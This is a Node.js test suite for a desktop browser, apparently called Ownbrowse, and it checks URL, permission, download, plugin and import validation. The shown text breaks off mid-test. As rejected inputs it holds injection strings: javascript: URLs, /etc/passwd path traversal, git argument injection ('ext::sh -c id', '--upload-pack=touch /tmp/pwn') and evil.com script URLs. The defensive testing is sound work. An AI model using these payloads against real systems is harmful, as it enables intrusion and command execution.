const test = require("node:test");
const assert = require("node:assert");
const { externalWebUrl, resolve, isAllowed, validateSettings, validateKeys, cleanState, futureState } = require("../src/main/url.js");

test("OS links accept only explicit, bounded HTTP(S) URLs", () => {
  assert.equal(externalWebUrl("HTTPS://Example.test/a%20b?q=1#part"), "https://example.test/a%20b?q=1#part");
  assert.equal(externalWebUrl("http://127.0.0.1:1234/"), "http://127.0.0.1:1234/");
  for (const input of [
    null, 23, "", "example.test", "//example.test", "--check", "about:blank", "file:///tmp/test",
    "javascript:alert(1)", "data:text/plain,hi", "ftp://example.test", "https://", "https:///example.test",
    " https://example.test", "https://example.test ", "https://exam\nple.test", "https://example.test/\u007f",
    "https://user:pass@example.test/", "https://@example.test/", "https://example.test\\path",
    "https://example.test/" + "a".repeat(8192), "https://example.test/" + "ü".repeat(1500),
  ]) assert.equal(externalWebUrl(input), null, String(input).slice(0, 80));
  const base = "https://example.test/";
  assert.equal(externalWebUrl(base.padEnd(8192, "a")), base.padEnd(8192, "a"));
});

test("problem report: only the exact app and system details are encoded", () => {
  const { problemReportUrl } = require("../src/main/problemreport.js");
  const url = new URL(problemReportUrl("0.2.9+build.42", "macOS", "15.7.3", "arm64", "private"));
  assert.equal(url.origin + url.pathname, "https://github.com/gabrielgorz/ownbrowse/issues/new");
  assert.deepStrictEqual([...url.searchParams], [
    ["body", "Ownbrowse version: 0.2.9+build.42\nOS: macOS 15.7.3\nArchitecture: arm64"],
  ]);
});

test("problem report: the website links directly to the blank composer without the app", () => {
  const html = require("node:fs").readFileSync(require("node:path").join(__dirname, "../site/index.html"), "utf8");
  assert.match(html, /<a class="btn ghost" href="https:\/\/github\.com\/gabrielgorz\/ownbrowse\/issues\/new">Report a problem<\/a>/);
});

test("improvement: app and website open the same public draft with prompts and no device data", () => {
  const { improvementUrl } = require("../src/main/problemreport.js");
  const html = require("node:fs").readFileSync(require("node:path").join(__dirname, "../site/index.html"), "utf8");
  const siteLink = html.match(/href="([^"]+)">Suggest an improvement<\/a>/);
  assert.ok(siteLink, "site has a suggestion fallback");
  for (const href of [improvementUrl(), siteLink[1]]) {
    const url = new URL(href);
    assert.equal(url.origin + url.pathname, "https://github.com/gabrielgorz/ownbrowse/issues/new");
    assert.deepStrictEqual([...url.searchParams], [
      ["body", "Request type: Improvement\n\nWhat are you trying to achieve?\n\nWhat is your current workaround?\n\nWhat outcome would you like?"],
    ]);
  }
});

test("resolve: domain, search, dangerous scheme", () => {
  assert.equal(resolve("github.com"), "https://github.com/");
  assert.equal(resolve("localhost:3000/x"), "http://localhost:3000/x");
  assert.equal(resolve("https://a.com/p?q=1"), "https://a.com/p?q=1");
  assert.match(resolve("receita de bolo"), /^https:\/\/www\.google\.com\/search\?q=receita%20de%20bolo$/);
  assert.equal(resolve("claude", "https://x.test/?q=%s"), "https://x.test/?q=claude");   // a loose word is a search, not a domain
  for (const bad of ["javascript:alert(1)", "file:///etc/passwd", "data:text/html,<b>x", "chrome://settings", ""]) assert.equal(resolve(bad), null, bad);
});
test("allowed only http(s) and about:blank", () => {
  assert.ok(isAllowed("https://a.com") && isAllowed("http://a.com") && isAllowed("about:blank"));
  assert.ok(!isAllowed("file:///x") && !isAllowed("javascript:1") && !isAllowed("junk"));
});
test("validate config", () => {
  assert.equal(validateSettings({ tab_layout: "top", search: "https://d.com/?q=%s", home: "https://d.com" }), null);
  assert.equal(validateSettings({ tab_layout: "top", search: "https://d.com/?q=%s", home: "https://d.com", sleep_after_min: 30 }), null);
  assert.ok(validateSettings({ tab_layout: "top", search: "https://d.com/?q=%s", home: "https://d.com", sleep_after_min: "30" }));
  assert.ok(validateSettings({ tab_layout: "sidebar", search: "https://d.com/?q=%s", home: "https://d.com" }));
  assert.ok(validateSettings({ tab_layout: "arc", search: "javascript:%s", home: "https://d.com" }));
  assert.equal(validateKeys({ "CommandOrControl+T": "new-tab" }), null);
  assert.ok(validateKeys({ "CommandOrControl+T": "format-disk" }));
  assert.ok(validateKeys({ "T": "new-tab" }));
});
test("cleanState: accepts the good, discards junk and dangerous scheme", () => {
  const good = { version: 2, spaces: [{ id: 1, name: "Main", color: "#7c7cf5", pinnedTabs: [{ url: "https://a.com/", title: "A", favicon: "https://a.com/i.png" }], tabs: [] }], activeSpace: 1 };
  assert.deepEqual(cleanState(good), good);
  const dirty = { spaces: [{ id: 1, name: "X", color: "red", pinnedTabs: [] }, { id: 2, name: "Y", color: "#112233", pinnedTabs: [{ url: "javascript:1" }, { url: "file:///x" }, { url: "https://ok.com", favicon: "javascript:1" }] }], activeSpace: 99 };
  const r = cleanState(dirty);
  assert.equal(r.spaces.length, 1);                       // invalid color disappears
  assert.deepEqual(r.spaces[0].pinnedTabs.map(f => f.url), ["https://ok.com/".replace(/\/$/, "")]);
  assert.equal(r.spaces[0].pinnedTabs[0].favicon, "");          // a favicon that is not http(s) is discarded
  assert.equal(r.activeSpace, 2);                           // nonexistent active falls back to the first
  assert.equal(cleanState(null), null);
  const { version, ...noVersion } = good;
  assert.deepEqual(cleanState(noVersion), good);                          // old file, without the field, is read as version 1
  assert.equal(cleanState({ ...good, version: 3 }), null);                 // from a future version: does not interpret
  assert.equal(cleanState({ ...good, version: "1" }), null);
  assert.ok(futureState({ version: 99 }) && !futureState(good) && !futureState(null));
  assert.equal(cleanState({ spaces: [] }), null);
});
test("cleanState: open tabs are http(s) only, capped at 200, and a version 1 file reads as no open tabs", () => {
  const sp = tabs => ({ version: 2, spaces: [{ id: 1, name: "M", color: "#7c7cf5", pinnedTabs: [], tabs }], activeSpace: 1 });
  const r = cleanState(sp([{ url: "https://a.com/", title: "A", active: true }, { url: "javascript:1" }, { url: "file:///etc/passwd" }, { url: "data:text/html,x" }, { url: "about:blank" }, { url: "ownbrowse:welcome" }, null, 5, { url: 7 }, { url: "http://b.com/", title: "x".repeat(999), active: "yes" }]));
  assert.deepEqual(r.spaces[0].tabs.map(t => [t.url, t.active]), [["https://a.com/", true], ["http://b.com/", false]]);
  assert.equal(r.spaces[0].tabs[1].title.length, 200);
  assert.equal(cleanState(sp(Array.from({ length: 300 }, (_, i) => ({ url: "https://a.com/" + i })))).spaces[0].tabs.length, 200);
  assert.equal(cleanState(sp("nope")).spaces[0].tabs.length, 0);
  assert.deepEqual(cleanState({ version: 1, spaces: [{ id: 1, name: "M", color: "#7c7cf5", pinnedTabs: [] }], activeSpace: 1 }).spaces[0].tabs, []);
});

const PX = require("../src/main/pageux.js");
test("page ux: zoom steps go 25%..500%, 0 resets, and the origin store is cleaned and capped", () => {
  assert.equal(PX.zoomStep(1, 1), 1.1); assert.equal(PX.zoomStep(1, -1), 0.9); assert.equal(PX.zoomStep(1.2, 1), 1.25); assert.equal(PX.zoomStep(1.2, -1), 1.1); assert.equal(PX.zoomStep(3, 0), 1);
  assert.equal(PX.zoomStep(5, 1), 5); assert.equal(PX.zoomStep(0.25, -1), 0.25); assert.equal(PX.zoomStep(NaN, 1), 1.1);
  const m = {}; PX.setZoom(m, "https://a.com", 1.5); assert.deepEqual(m, { "https://a.com": 1.5 }); PX.setZoom(m, "https://a.com", 1); assert.deepEqual(m, {});
  const hostile = { version: 1, origins: { "https://ok.com": 2, "javascript:1": 2, "file:///x": 2, "https://big.com": 99, "https://neg.com": -1, "https://str.com": "2", "https://one.com": 1, "https://a.com/path": 2 } };
  assert.deepEqual(PX.cleanZoom(hostile), { "https://ok.com": 2 });
  assert.deepEqual(PX.cleanZoom("x"), {}); assert.deepEqual(PX.cleanZoom({ version: 9, origins: { "https://ok.com": 2 } }), {});
  const big = { version: 1, origins: Object.fromEntries(Array.from({ length: 600 }, (_, i) => [`https://h${i}.com`, 2])) };
  assert.equal(Object.keys(PX.cleanZoom(big)).length, 500);
  const m2 = {}; for (let i = 0; i < 501; i++) PX.setZoom(m2, `https://h${i}.com`, 2); assert.equal(Object.keys(m2).length, 500); assert.ok(!m2["https://h0.com"]);
});
test("page ux: the closed-tab stack keeps only real, non-private pages, at most 25", () => {
  const st = [];
  for (const a of [{ url: "about:blank" }, { url: "https://p.com", private: true }, { url: "https://k.com", kind: "terminal" }, { url: "https://pin.com", pinned: true }, { url: "file:///x" }, { url: "https://a.com", title: "A", space: 2 }]) PX.pushClosed(st, a);
  assert.deepEqual(st, [{ url: "https://a.com", title: "A", space: 2 }]);
  for (let i = 0; i < 40; i++) PX.pushClosed(st, { url: "https://x.com/" + i, space: 1 });
  assert.equal(st.length, 25); assert.equal(st.at(-1).url, "https://x.com/39");
});
test("page ux: the context-menu model for link, image, selection, editable and page", () => {
  const ids = p => PX.menuModel(p, { canGoBack: true }).map(i => i === "sep" ? "-" : i.id).join(",");
  assert.equal(ids({ linkURL: "https://a.com/x" }), "open-link,copy-link,-,inspect");
  assert.equal(ids({ linkURL: "javascript:alert(1)" }), "back,forward,reload,-,print,-,inspect");   // a hostile link is not offered
  assert.equal(ids({ mediaType: "image", srcURL: "https://a.com/i.png" }), "open-image,copy-image-url,save-image,-,inspect");
  assert.equal(ids({ mediaType: "image", srcURL: "data:image/png;base64,AA" }), "back,forward,reload,-,print,-,inspect");
  assert.equal(ids({ linkURL: "https://a.com", mediaType: "image", srcURL: "https://a.com/i.png" }), "open-link,copy-link,-,open-image,copy-image-url,save-image,-,inspect");
  assert.equal(ids({ selectionText: "hello world" }), "copy,search,-,inspect");
  const s = PX.menuModel({ selectionText: "x".repeat(100) }).find(i => i.id === "search"); assert.ok(s.label.length < 60 && s.arg.length === 100);
  assert.equal(ids({ isEditable: true, editFlags: { canPaste: true } }), "cut,copy,paste,select-all,-,inspect");
  assert.equal(ids({ isEditable: true, misspelledWord: "teh", dictionarySuggestions: ["the", "ten"] }), "replace-word,replace-word,-,cut,copy,paste,select-all,-,inspect");
  const ed = PX.menuModel({ isEditable: true, editFlags: { canPaste: true } }); assert.equal(ed.find(i => i.id === "paste").enabled, true); assert.equal(ed.find(i => i.id === "cut").enabled, false);
  assert.equal(ids({}), "back,forward,reload,-,print,-,inspect");
  assert.equal(PX.menuModel({}, { canGoBack: false }).find(i => i.id === "back").enabled, false);
});

const { generateGuide, readCss, settingsSchema, keysSchema } = require("../src/main/guide.js");
const { ACTIONS, ACTION_DESCRIPTIONS, SETTINGS_FIELDS } = require("../src/main/url.js");
const fs = require("node:fs"), path = require("node:path");
const css = fs.readFileSync(path.join(__dirname, "../src/shell/base.css"), "utf8");

test("guide: cites every action, every field and every CSS variable (nothing is left out)", () => {
  const g = generateGuide({ home: "/x/ownbrowse", actions: ACTION_DESCRIPTIONS, fields: SETTINGS_FIELDS, css, version: "t" });
  for (const a of ACTIONS) assert.ok(g.includes(`\`${a}\``), "action " + a);
  for (const c of Object.keys(SETTINGS_FIELDS)) assert.ok(g.includes(`\`${c}\``), "field " + c);
  const { variables, selectors } = readCss(css);
  assert.ok(variables.length >= 8 && variables.some(v => v.name === "--space-color"));
  for (const v of variables) assert.ok(g.includes(v.name), "variable " + v.name);
  assert.ok(selectors.includes("#palette-box") && selectors.includes(".tab") && selectors.includes(".fav"));
  assert.ok(!selectors.some(s => /^\.\d/.test(s)), "a decimal number is not a selector");
  assert.match(g, /Control\+Alt\+Shift\+Escape/);
});
test("defaults and schemas stay consistent with the validator", () => {
  const dir = path.join(__dirname, "../defaults");
  const settingsPath = JSON.parse(fs.readFileSync(path.join(dir, "settings.json"), "utf8"));
  assert.equal(validateSettings(settingsPath), null);
  for (const [k, c] of Object.entries(SETTINGS_FIELDS)) assert.deepEqual(settingsPath[k], c.defaultValue, "default of " + k + " differs from the defaults file");
  assert.equal(require("../src/main/url.js").checkConfig(dir).length, 0);
  assert.equal(validateKeys(JSON.parse(fs.readFileSync(path.join(dir, "keys.json"), "utf8"))), null);
  assert.deepEqual(keysSchema(ACTION_DESCRIPTIONS).additionalProperties.enum, ACTIONS);
  assert.deepEqual(Object.keys(settingsSchema(SETTINGS_FIELDS).properties), Object.keys(SETTINGS_FIELDS));
});

const { searchHistory, trim, MAX } = require("../src/main/history.js");
test("history: search by terms, recent first, no duplicates", () => {
  const e = [{ url: "https://a.com/x", title: "Receita de bolo", t: 1 }, { url: "https://b.com", title: "Bolo de cenoura", t: 3 }, { url: "https://a.com/x", title: "Receita de bolo", t: 5 }, { url: "https://c.com", title: "Carros", t: 9 }];
  assert.deepEqual(searchHistory(e, "bolo").map(x => x.url), ["https://a.com/x", "https://b.com"]);   // a.com most recent (t=5) and only once
  assert.deepEqual(searchHistory(e, "bolo cenoura").map(x => x.url), ["https://b.com"]);              // all the terms
  assert.equal(searchHistory(e, "zzz").length, 0);
  assert.equal(searchHistory(e, "").length, 3);                                                         // no term: the most recent
  assert.equal(searchHistory(e, "", 2).length, 2);
});
test("history: pruning keeps only the most recent", () => {
  const m = new Map(); for (let i = 0; i < MAX + 10; i++) m.set("https://x.com/" + i, { url: "https://x.com/" + i, title: "", t: i });
  trim(m);
  assert.equal(m.size, MAX); assert.ok(!m.has("https://x.com/0") && m.has("https://x.com/" + (MAX + 9)));
});

const { safeName, unique } = require("../src/main/downloads.js");
test("downloads: a name coming from the site never leaves the folder nor uses a forbidden character", () => {
  assert.equal(safeName("../../etc/passwd"), "passwd");
  assert.equal(safeName("C:\\Windows\\system32\\x.dll"), "x.dll");
  assert.equal(safeName('a<b>:"c|d?e*.txt'), "a_b___c_d_e_.txt");
  assert.equal(safeName("  ..oculto. "), "oculto");
  assert.equal(safeName("CON.txt"), "_CON.txt");
  assert.equal(safeName(""), "download");
  assert.equal(safeName("..."), "download");
  const long = safeName("a".repeat(400) + ".pdf"); assert.ok(long.length <= 150 && long.endsWith(".pdf"));
});
test("downloads: a repeated name gets (1), (2)", () => {
  const P = require("node:path"), already = new Set([P.join("/d", "a.txt"), P.join("/d", "a (1).txt")]);   // (Windows joins with a backslash)
  assert.equal(unique("/d", "b.txt", p => already.has(p)), "b.txt");
  assert.equal(unique("/d", "a.txt", p => already.has(p)), "a (2).txt");
});

const { ASKS, ALLOWED, originOf, requestText, decision, cleanPermissions } = require("../src/main/permissions.js");
test("permissions: request text, origin and what it never asks", () => {
  assert.equal(originOf("https://meet.google.com/abc?x=1"), "https://meet.google.com");
  assert.equal(originOf("file:///etc/passwd"), null); assert.equal(originOf("javascript:1"), null); assert.equal(originOf("junk"), null);
  assert.equal(requestText("https://meet.google.com", "media", ["video", "audio"]), "meet.google.com wants to use the camera and the microphone");
  assert.equal(requestText("https://a.com", "media", ["audio"]), "a.com wants to use the microphone");
  assert.equal(requestText("https://a.com", "geolocation"), "a.com wants to know your location");
  assert.ok(ALLOWED.has("fullscreen") && !("fullscreen" in ASKS));          // what is allowed does not ask
  assert.ok(!("openExternal" in ASKS) && !("mediaKeySystem" in ASKS));          // what is not here is silently denied
});
test("permissions: stored decision and file cleaning", () => {
  const sites = { "https://a.com": { media: "allow", geolocation: "deny" } };
  assert.equal(decision(sites, "https://a.com", "media"), "allow"); assert.equal(decision(sites, "https://a.com", "midi"), undefined); assert.equal(decision(sites, "https://b.com", "media"), undefined);
  const dirty = { version: 1, sites: { "https://ok.com": { media: "allow", exec: "allow", notifications: "maybe" }, "javascript:1": { media: "allow" }, "https://x.com/path": { media: "allow" }, "https://nulo.com": null } };
  assert.deepEqual(cleanPermissions(dirty), { "https://ok.com": { media: "allow" } });   // unknown permission, bad value, origin that is not an origin: all discarded
  assert.deepEqual(cleanPermissions(null), {}); assert.deepEqual(cleanPermissions({ version: 9, sites: {} }), {});
});

const { cleanBookmarks, toggle } = require("../src/main/bookmarks.js");
test("bookmarks: toggling bookmarks and unbookmarks, and only accepts a real page", () => {
  let r = toggle([], { url: "https://a.com/x", title: "A" }, 5); assert.equal(r.isBookmarked, true); assert.equal(r.list[0].url, "https://a.com/x");
  r = toggle(r.list, { url: "https://b.com", title: "B" }, 6); assert.deepEqual(r.list.map(x => x.url), ["https://b.com", "https://a.com/x"]);   // the newest first
  r = toggle(r.list, { url: "https://a.com/x", title: "A" }, 7); assert.equal(r.isBookmarked, false); assert.deepEqual(r.list.map(x => x.url), ["https://b.com"]);
  for (const bad of ["about:blank", "file:///x", "javascript:1", ""]) assert.equal(toggle([], { url: bad, title: "x" }, 1).isBookmarked, false, bad);
});
test("bookmarks: cleaning the file discards junk and repeats", () => {
  const d = { version: 1, items: [{ url: "https://ok.com", title: "ok", t: 1 }, { url: "https://ok.com", title: "dup", t: 2 }, { url: "javascript:1", t: 3 }, { url: "file:///x", t: 4 }, { url: "https://no-t.com" }, null, { url: 5, t: 1 }] };
  assert.deepEqual(cleanBookmarks(d).items, [{ url: "https://ok.com", title: "ok", t: 1 }]);
  for (const bad of [null, { version: 9, items: [] }, { items: "x" }]) assert.deepEqual(cleanBookmarks(bad), { folders: [], items: [] });
});

const { API_INTERFACE, settingsDefaults, withDefaults, missingShortcuts, chooseInterface, interfaceRequest } = require("../src/main/layers.js");
test("layers: a new setting gets the default without rewriting the user's file", () => {
  const user = { tab_layout: "top", theme: "light" };   // old file: has no sleep_after_min nor history
  const r = withDefaults(SETTINGS_FIELDS, user);
  assert.equal(r.tab_layout, "top"); assert.equal(r.theme, "light");                     // what the user chose holds
  assert.equal(r.sleep_after_min, 30); assert.equal(r.history, true);            // what was missing comes from the default
  assert.deepEqual(user, { tab_layout: "top", theme: "light" });                      // and their object/file does not change
  assert.deepEqual(Object.keys(settingsDefaults(SETTINGS_FIELDS)), Object.keys(SETTINGS_FIELDS));
});
test("title_bar: only accepts native or custom", () => {
  const base = { tab_layout: "arc", search: "https://d.com/?q=%s", home: "https://d.com" };
  assert.equal(validateSettings({ ...base, title_bar: "custom" }), null); assert.equal(validateSettings({ ...base, title_bar: "native" }), null);
  assert.ok(validateSettings({ ...base, title_bar: "escondida" }));
});
test("layers: new shortcuts are listed, never put back", () => {
  const defaultValue = { "CommandOrControl+T": "palette-new-tab", "CommandOrControl+F": "find-in-page", "CommandOrControl+W": "close-tab" };
  const user = { "CommandOrControl+T": "palette-new-tab", "Alt+W": "close-tab" };   // swapped W for Alt+W and does not have the F
  assert.deepEqual(missingShortcuts(defaultValue, user), [{ keyName: "CommandOrControl+F", action: "find-in-page" }]);   // close-tab already has another key: does not count
  assert.deepEqual(missingShortcuts(defaultValue, {}).length, 3); assert.deepEqual(missingShortcuts({}, user), []);
});
test("layers: only uses the user's interface if it is complete and on the right API", () => {
  const ok = { hasDir: true, hasIndex: true, manifest: { api: API_INTERFACE } };
  assert.equal(chooseInterface(ok).use, "user");
  assert.equal(chooseInterface({ hasDir: false }).use, "default"); assert.equal(chooseInterface({ hasDir: false }).notice, undefined);   // no clone: nothing to warn about
  for (const bad of [{ ...ok, hasIndex: false }, { ...ok, manifest: null }, { ...ok, manifest: { api: "1" } }, { ...ok, manifest: { api: API_INTERFACE + 1 } }, { ...ok, manifest: { api: API_INTERFACE - 1 } }]) {
    const r = chooseInterface(bad); assert.equal(r.use, "default"); assert.match(r.notice, /folder/);   // falls back to the default and says why, without touching the clone
  }
});
test("layers: the interface never fetches code from the network", () => {
  for (const u of ["file:///x/index.html", "data:text/css,a", "devtools://x", "blob:abc"]) assert.ok(interfaceRequest(u, "script"), u);
  assert.ok(!interfaceRequest("https://site.com/favicon.ico", "image"));      // not even an image: the icons arrive ready (data:)
  for (const [u, kind] of [["https://evil.com/x.js", "script"], ["http://evil.com/x", "xhr"], ["https://evil.com/", "mainFrame"], ["https://evil.com/s.css", "stylesheet"], ["ws://evil.com", "webSocket"], ["ftp://x/y", "image"]]) assert.ok(!interfaceRequest(u, kind), u + " " + kind);
});

const { LIMIT, isValidMime, toDataUrl, key, isDataUrlOk } = require("../src/main/favicon.js");
test("favicon: only an image of a known type, and only an image data: comes back from the cache", () => {
  assert.equal(isValidMime("image/png"), "image/png"); assert.equal(isValidMime("IMAGE/SVG+XML; charset=utf-8"), "image/svg+xml");
  for (const bad of ["text/html", "application/javascript", "image/x-evil", "", undefined]) assert.equal(isValidMime(bad), null, String(bad));
  const d = toDataUrl("image/png", Buffer.from([1, 2, 3])); assert.equal(d, "data:image/png;base64,AQID"); assert.ok(isDataUrlOk(d));
  for (const bad of ["https://x.com/i.png", "javascript:1", "data:text/html;base64,PHNjcmlwdD4=", "data:image/png,naobase64", 5, null, "data:image/png;base64," + "A".repeat(LIMIT * 2)]) assert.ok(!isDataUrlOk(bad), String(bad).slice(0, 30));
  assert.equal(key("https://a.com/i.ico").length, 40); assert.notEqual(key("https://a.com/i.ico"), key("https://b.com/i.ico"));
});

const P = require("../src/main/plugins.js");
const good = { api: 0, id: "my-theme", name: "My Theme", version: "1.0.0", license: "MIT", author: "eu", permissions: ["interface.style"], style: "style.css" };
test("plugins: a good manifest passes clean, and unknown fields are discarded", () => {
  const r = P.validateManifest({ ...good, malicious: "x", exec: "rm -rf" });
  assert.ok(r.manifest && !("malicioso" in r.manifest) && !("exec" in r.manifest)); assert.deepEqual(r.warnings, []);
  const cmd = P.validateManifest({ api: 0, id: "open-hn", name: "HN", version: "0.1.0", permissions: ["commands", "tabs.control"], code: "c.js", commands: [{ id: "open", title: "Open HN" }] });
  assert.ok(cmd.manifest); assert.ok(cmd.warnings.some(a => /license/.test(a)));   // without license and author: warns, does not refuse
});
test("plugins: hostile or incoherent manifests are refused with the reason", () => {
  const refuse = (m, re) => { const r = P.validateManifest(m); assert.ok(r.error && re.test(r.error), JSON.stringify(m).slice(0, 80) + " -> " + r.error); };
  refuse(null, /object/); refuse([], /object/); refuse({ ...good, api: 1 }, /api/);
  for (const id of ["A", "../x", "x", "with space", "a".repeat(41), "theme_x", ""]) refuse({ ...good, id }, /id/);
  refuse({ ...good, version: "1" }, /version/); refuse({ ...good, name: "  " }, /name/); refuse({ ...good, name: "a\nb" }, /name/);
  refuse({ ...good, permissions: ["terminal"] }, /unknown/); refuse({ ...good, permissions: ["pages.js"] }, /unknown/); refuse({ ...good, permissions: "commands" }, /permissions/);
  for (const style of ["../x.css", "/etc/x.css", "a\\b.css", "x.js", ".git/x.css", "a/../b.css", "a b.css", "x.css\u0000"]) refuse({ ...good, style }, /style/);
  refuse({ ...good, permissions: [] }, /interface\.style/);                                                                           // uses style without declaring
  refuse({ api: 0, id: "ab", name: "x", version: "1.0.0", permissions: ["commands"], code: "c.js" }, /without "commands"/);                // code without commands
  refuse({ api: 0, id: "ab", name: "x", version: "1.0.0", permissions: [], code: "c.js", commands: [{ id: "a", title: "A" }] }, /commands/); // commands without the permission
  refuse({ api: 0, id: "ab", name: "x", version: "1.0.0", permissions: ["commands"], commands: [{ id: "a", title: "A" }] }, /code/);
  refuse({ api: 0, id: "ab", name: "x", version: "1.0.0", permissions: ["commands"], code: "c.js", commands: [{ id: "a", title: "A" }, { id: "a", title: "B" }] }, /unique/);
});
test("plugins: the plugin's path never escapes the folder", () => {
  assert.equal(P.safeRelativePath("a/b.css", ".css"), "a/b.css"); assert.equal(P.safeRelativePath("../b.css", ".css"), null);
  const base = path.resolve("/tmp/plug");
  assert.equal(P.resolveInside(base, "a/b.css"), path.join(base, "a", "b.css")); assert.equal(P.resolveInside(base, "../outside.css"), null); assert.equal(P.resolveInside(base, "a/../../outside"), null);
  assert.equal(P.resolveInside(base, "/etc/passwd"), path.resolve("/etc/passwd").startsWith(base + path.sep) ? path.resolve("/etc/passwd") : null);
});
test("plugins: origin only a local folder or git https (no ssh, git://, file:, ext::, disguised argument)", () => {
  assert.deepEqual(P.validOrigin("https://github.com/a/b"), { kind: "git", url: "https://github.com/a/b" });
  assert.equal(P.validOrigin("/home/x/my-plugin").kind, "folder");
  assert.equal(P.validOrigin(require("node:path").resolve("My plugin")).kind, "folder");
  for (const bad of ["http://github.com/a/b", "ssh://git@github.com/a/b", "git://github.com/a/b", "git@github.com:a/b.git", "file:///tmp/x", "ext::sh -c id", "--upload-pack=touch /tmp/pwn", "-c core.x=y", "https://u:p@github.com/a/b", "https://github.com/a b", "", "relative/folder", "javascript:1", "https://a.com/x\n--foo"]) assert.equal(P.validOrigin(bad), null, bad);
  assert.equal(P.validOrigin("file:///tmp/x", { allowFile: true }).kind, "git");   // only the test turns this on
});
test("plugins: content hash changes with any file, and the diff shows what changed", () => {
  const e1 = [{ rel: "a.css", sha256: "11" }, { rel: "plugin.json", sha256: "22" }], h = P.hashContent(e1);
  assert.equal(P.hashContent([...e1].reverse()), h);                                  // order does not matter
  assert.notEqual(P.hashContent([{ rel: "a.css", sha256: "99" }, e1[1]]), h);         // changed file
  assert.notEqual(P.hashContent([...e1, { rel: "new.js", sha256: "33" }]), h);       // new file
  assert.notEqual(P.hashContent([{ rel: "b.css", sha256: "11" }, e1[1]]), h);         // renamed file
  assert.equal(P.hashFile(Buffer.from("a")).length, 64);
  const before = { manifest: { version: "1.0.0", permissions: ["commands"] }, files: new Map([["a.js", "1"], ["b.js", "2"]]) };
  const after = { manifest: { version: "1.1.0", permissions: ["commands", "tabs.read"] }, files: new Map([["a.js", "9"], ["c.js", "3"]]) };
  assert.deepEqual(P.diffPlugin(before, after), { added: ["c.js"], removedList: ["b.js"], changed: ["a.js"], newPermissions: ["tabs.read"], removedPermissions: [], version: { from: "1.0.0", to: "1.1.0" } });
  assert.ok(P.limitsOk({ n: 10, bytes: 1000 })); assert.ok(!P.limitsOk({ n: 201, bytes: 1 })); assert.ok(!P.limitsOk({ n: 1, bytes: P.BYTE_LIMIT + 1 }));
});
test("plugins: lock read from disk is cleaned (it may have been edited)", () => {
  const h = "a".repeat(64);
  const ok = P.cleanLock({ version: 1, plugins: { "my-theme": { origin: "https://x/y", commit: "b".repeat(40), version: "1.0.0", approvedPermissions: ["commands", "terminal"], hash: h, enabled: false, installedAt: 5 } } });
  assert.deepEqual(ok.plugins["my-theme"].approvedPermissions, ["commands"]); assert.equal(ok.plugins["my-theme"].enabled, false);     // invented permission disappears
  const dirty = P.cleanLock({ version: 1, plugins: { "../x": { hash: h }, "good-id": { hash: "curto" }, "other-id": null, "ok-id": { hash: h, commit: "xyz" } } });
  assert.deepEqual(Object.keys(dirty.plugins), ["ok-id"]); assert.equal(dirty.plugins["ok-id"].commit, null); assert.equal(dirty.plugins["ok-id"].enabled, true);
  assert.deepEqual(P.cleanLock(null).plugins, {}); assert.deepEqual(P.cleanLock({ version: 9, plugins: {} }).plugins, {});
  assert.equal(P.highestLevel(["commands", "interface.style"]), "high");
});

const I = require("../src/main/importer.js");
const NOW = Date.UTC(2026, 11, 1);
test("import: other browsers' dates become milliseconds, and the absurd becomes 0", () => {
  const ms = Date.UTC(2024, 0, 17, 21, 20);
  assert.equal(I.webkitToMs((ms + 11644473600000) * 1000, NOW), ms);                 // Chrome: microseconds since 1601
  assert.equal(I.firefoxToMs(ms * 1000, NOW), ms);                                   // Firefox: microseconds since 1970
  assert.equal(I.arcToMs((ms - 978307200000) / 1000, NOW), ms);                      // Apple: seconds since 2001
  for (const bad of [0, -5, "abc", null, undefined, NaN, 1e30, (NOW + 5 * 86400000 + 11644473600000) * 1000]) assert.equal(I.webkitToMs(bad, NOW), 0, String(bad));   // far future, before 2000, junk
  assert.equal(I.firefoxToMs(86400000 * 1000, NOW), 0);                              // 1970-01-02: before 2000
});
test("import: only http(s) gets in, and title, URL and folder are limited and cleaned", () => {
  assert.ok(I.cleanEntry({ url: "https://a.com/x", title: "A", t: 5 }));
  for (const u of ["javascript:alert(1)", "file:///etc/passwd", "data:text/html,<b>x", "chrome://settings", "about:blank", "ftp://x/y", "https://", "", null, 5, "https://a.com/" + "x".repeat(2000)]) assert.equal(I.cleanEntry({ url: u, title: "x", t: 1 }), null, String(u).slice(0, 30));
  const e = I.cleanEntry({ url: "https://a.com", title: "a\u0000b\nc" + "z".repeat(500), t: -1, folder: "p\u0007q" });
  assert.ok(e.title.length <= 200 && !/[\u0000-\u001f]/.test(e.title + e.folder)); assert.equal(e.t, 0);
});
test("import: Chromium (bookmarks with folders, history)", () => {
  const day = (n) => String((Date.UTC(2024, 0, n) + 11644473600000) * 1000);
  const json = { roots: {
    bookmark_bar: { type: "folder", name: "Bar", children: [ { type: "url", name: "A", url: "https://a.com/", date_added: day(1) }, { type: "folder", name: "Work", children: [ { type: "url", name: "B", url: "https://b.com/", date_added: day(2) }, { type: "folder", name: "Background", children: [{ type: "url", name: "C", url: "https://c.com/" }] } ] },
      { type: "url", name: "XSS", url: "javascript:alert(1)" }, { type: "url", name: "Dup", url: "https://a.com/" } ] },
    other: { type: "folder", name: "Others", children: [{ type: "url", name: "D", url: "https://d.com/" }] }, synced: { type: "folder", name: "Cel", children: [] }, junk: { type: "url", url: "https://should-not-get-in.com" } } };
  const r = I.chromiumBookmarks(json, NOW);
  assert.deepEqual(r.map(x => x.url), ["https://a.com/", "https://b.com/", "https://c.com/", "https://d.com/"]);   // javascript: and repeats left out; unknown root ignored
  assert.deepEqual(r.map(x => x.folder), ["Bookmarks bar", "Bookmarks bar / Work", "Bookmarks bar / Work / Background", "Other bookmarks"]);
  assert.equal(r[0].t, Date.UTC(2024, 0, 1));
  assert.deepEqual(I.chromiumBookmarks(null), []); assert.deepEqual(I.chromiumBookmarks({ roots: "x" }), []); assert.deepEqual(I.chromiumBookmarks({ roots: { bookmark_bar: { type: "folder", children: "x" } } }), []);
  const background = { type: "folder", name: "n", children: [] }; let p = background; for (let i = 0; i < 50; i++) { const f = { type: "folder", name: "n", children: [] }; p.children.push(f); p = f; } p.children.push({ type: "url", name: "background", url: "https://background.com/" });
  assert.equal(I.chromiumBookmarks({ roots: { bookmark_bar: background } }, NOW).length, 0);                          // absurd depth: ignored, without blowing the stack
